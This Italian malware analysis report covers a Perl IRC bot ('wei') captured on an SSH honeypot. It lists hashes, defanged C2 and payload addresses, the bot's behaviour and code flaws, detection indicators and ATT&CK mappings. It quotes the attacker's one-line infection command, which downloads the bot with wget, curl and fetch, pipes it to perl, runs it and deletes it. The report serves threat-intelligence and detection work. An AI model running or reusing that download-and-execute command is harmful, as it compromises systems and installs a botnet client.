# 17 — Bot IRC in Perl (`wei`)

Cattura `2026-12-08 15:53 UTC`, honeypot SSH. Solo lettura del sorgente: **mai eseguito**, nessuna connessione al C2.

## Dati principali

| | |
|---|---|
| File | `wei`, 65129 byte, 1955 righe, Perl |
| SHA-256 | `707773343261488cb5b754d9831bb24f183cbc11753a7cadac520ea41577ffb5` |
| Si presenta come | `LiGhT's Modded perlbot v2`, `Devising's Modded Perl Bot` |
| C2 | `210.143.111[.]146:3303` (IRC), canale `#x2`, chiave `!` |
| Server payload | `hxxp://139.59.105[.]251/wei` (AS14061, DigitalOcean) |
| Attaccante | `152.42.220[.]164` (AS14061, DigitalOcean) |

## Catena d'infezione

1. `2026-12-07 21:45` e `22:59`: lo stesso IP prova l'accesso SSH come `root` con password vuota.
2. `2026-12-08 15:53`: torna (client `libssh_0.9.3`) ed esegue un solo comando:

```
uname -a; nproc; wget -qO - hxxp://139.59.105[.]251/wei|perl ; cd /tmp ; curl -O hxxp://139.59.105[.]251/wei ; fetch hxxp://139.59.105[.]251/wei ; perl wei ;rm -rf wei*
```

Tre strumenti di download in fila, per funzionare su Linux e BSD. Con `wget … | perl` lo script non tocca il disco.

## Comportamento

- Si rinomina `/usr/sbin/mysql`, ignora `INT`, `HUP`, `TERM` e si stacca in background.
- **Nessuna persistenza**: nel codice non ci sono crontab, script di avvio o chiavi SSH. Un riavvio lo elimina.
- Il server C2 si può cambiare passando un argomento allo script.

## Difetti del codice

- **Il controllo del padrone è solo il nickname** (`w`): niente password né maschera host. Chiunque ottenga quel nickname sul server comanda tutti i bot.
- Un "trova e sostituisci" ha alterato il sorgente: `gcc` → `gunix`, `Accept` → `Aunixept`, `success` → `suunixess`, `rootable` → `unixable`. La compilazione del SYN flood e le funzioni che chiamano `is_suunixess` non possono funzionare.
- Il comando `@udp` assegna un valore a `$2`, in sola lettura in Perl: dalla lettura del codice va in errore.
- `logcleaner` e `back` rispondono solo con una battuta; la reverse shell vera è `shhcon`, la cancellazione dei log è `Cleandabitch`.

## Rilevamento

- Regola [`../yara/perlbot_irc_wei.yar`](../../../../yara/perlbot_irc_wei.yar).
- Un processo chiamato `/usr/sbin/mysql` il cui eseguibile è `perl`.
- Traffico IRC in uscita verso `3303/tcp`; nickname `LINUX<numero>`; campo *realname* `id; uname -` (testo letterale, non eseguito).
- Intestazione HTTP `Aunixept: */*` nei flood: è un errore tipico di questa variante.
- Risposta CTCP `VERSION mIRC v7.25 CyberBot`.
- File `/var/tmp/pids`.

## MITRE ATT&CK (20.1)

| Tecnica | Nome | Evidenza | Fonte |
|---|---|---|---|
| `T1059` | Command and Scripting Interpreter | script Perl, shell su comando | codice |
| `T1105` | Ingress Tool Transfer | `wget`/`curl`/`fetch` del payload | osservato |
| `T1082` | System Information Discovery | `uname -a`, `nproc` | osservato |
| `T1070.004` | File Deletion | `rm -rf wei*` | osservato |
| `T1036.005` | Match Legitimate Resource Name or Location | processo rinominato `/usr/sbin/mysql` | codice |
| `T1071` | Application Layer Protocol | comando e controllo via IRC | codice |
| `T1046` | Network Service Discovery | comandi `portscan` e `nmap` | codice |
| `T1090` | Proxy | installazione di un proxy SOCKS5 | codice |
| `T1498.001` | Direct Network Flood | flood UDP | codice |
| `T1499.002` | Service Exhaustion Flood | flood TCP e HTTP | codice |

## Indirizzi citati nel codice

Oltre al C2, lo script contiene indirizzi di motori di ricerca, SourceForge, milw0rm e Packet Storm (siti legittimi o dismessi) e i download `server.perpetual[.]pw`, `andromeda.covers[.]de` e `ttl.ugu[.]pl`. Sono ereditati dal kit originale e **non sono stati verificati**: non li abbiamo aggiunti alle blocklist.
